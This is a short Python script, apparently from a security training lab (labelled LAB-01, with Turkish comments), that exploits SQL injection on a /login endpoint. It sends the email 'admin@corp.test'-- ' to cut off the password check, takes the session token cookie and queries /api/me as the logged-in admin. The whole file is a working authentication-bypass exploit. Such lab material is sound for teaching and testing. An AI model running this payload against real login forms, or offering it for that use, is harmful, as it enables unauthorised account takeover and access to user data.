#!/usr/bin/env python3
"""LAB-01: /login uzerinde SQL injection ile kimlik dogrulama atlatma."""
import sys
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
# Tek tirnak e-postayi kapatir, -- parola kontrolunu yoruma cevirir.
payload = {"email": "admin@corp.test'-- ", "password": "parola-gereksiz"}
r = requests.post(f"{BASE}/login", data=payload, allow_redirects=False)
if r.status_code == 302 and "token" in r.cookies:
    token = r.cookies["token"]
    print("[+] Parola bilinmeden giris yapildi. Token alindi.")
    me = requests.get(f"{BASE}/api/me", cookies={"token": token})
    print("[+] /api/me ->", me.json())
else:
    print("[-] Basarisiz:", r.status_code)
